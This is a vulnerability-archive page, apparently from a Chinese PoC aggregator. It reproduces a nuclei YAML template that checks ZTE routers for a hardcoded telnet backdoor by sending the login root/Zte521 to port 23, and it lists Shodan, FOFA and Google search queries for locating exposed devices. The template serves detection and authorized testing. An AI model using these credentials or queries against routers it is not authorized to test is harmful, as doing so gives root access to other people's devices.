---
title: 'backdoored-zte: ZTE Router Panel - Detect'
cve: ''
severity: 高危
type: ''
vendor: 中兴
product: ZTE Router Panel
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/network/backdoor/backdoored-zte.yaml
biupoc_url: https://poc.biu.life/ti/tMgwoEjBhKKAtiXdAt1p-b8ic1MBtRL2Y2CMIDe8BXOECelUC-Q8w8nmD5Mkaf8AXhWg8QV7GZZmobco7A6gRNg
references:
- https://github.com/projectdiscovery/nuclei-templates
- https://s4e.io/tools/zte-router-backdoor-detection-scanner
- https://security.stackexchange.com/questions/211371/did-zte-put-a-backdoor-in-my-router-how-can-i-remove-it
- https://github.com/threat9/routersploit/blob/master/routersploit/modules/exploits/routers/zte/f460_f660_backdoor.py
- https://www.kb.cert.org/vuls/id/600724
- https://blog.talosintelligence.com/deep-dive-vulnerabilities-in-zte-router/
- https://github.com/projectdiscovery/nuclei-templates/issues/5648
---

# backdoored-zte: ZTE Router Panel - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tMgwoEjBhKKAtiXdAt1p-b8ic1MBtRL2Y2CMIDe8BXOECelUC-Q8w8nmD5Mkaf8AXhWg8QV7GZZmobco7A6gRNg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ZTE Router Panel
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Multiple ZTE router panels were detected. These routers have a telnet-hardcoded backdoor account that spawns root shell.shodan: http.html:"ZTE Corporation"fofa: title="F660"google: intitle:"F660" intext:"ZTE Corporation"

## PoC

```yaml
id: backdoored-zte

info:
  name: ZTE Router Panel - Detect
  author: its0x08
  severity: critical
  description: |
    Multiple ZTE router panels were detected. These routers have a telnet-hardcoded backdoor account that spawns root shell.
  reference:
    - https://www.exploit-db.com/ghdb/7179
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-912
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"ZTE Corporation"
  tags: edb,network,zte,telnet,backdoor,router,tcp,vuln
tcp:
  - host:
      - "{{Hostname}}"
    port: 23
    inputs:
      - data: "root\r\n"
      - data: "Zte521\r\n\r\n"
        read: 1024

    matchers:
      - type: word
        words:
          - "BusyBox"

    extractors:
      - type: regex
        regex:
          - '[A-Z]{1,}[0-9]{3,4}'
# digest: 4a0a00473045022072842be76221acbdee33856cbd895c0f5cfcd428294f9fb40a0e1f1f1a79376a022100bb0974141a12135662b0d0e42527ad3cd4aa12db1bc799e7dde199e018817640:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_backdoored-zte-zte-router-panel-detect.yaml`](../../pocs/2025/2025_backdoored-zte-zte-router-panel-detect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/network/backdoor/backdoored-zte.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://s4e.io/tools/zte-router-backdoor-detection-scanner
- https://security.stackexchange.com/questions/211371/did-zte-put-a-backdoor-in-my-router-how-can-i-remove-it
- https://github.com/threat9/routersploit/blob/master/routersploit/modules/exploits/routers/zte/f460_f660_backdoor.py
- https://www.kb.cert.org/vuls/id/600724
- https://blog.talosintelligence.com/deep-dive-vulnerabilities-in-zte-router/
- https://github.com/projectdiscovery/nuclei-templates/issues/5648
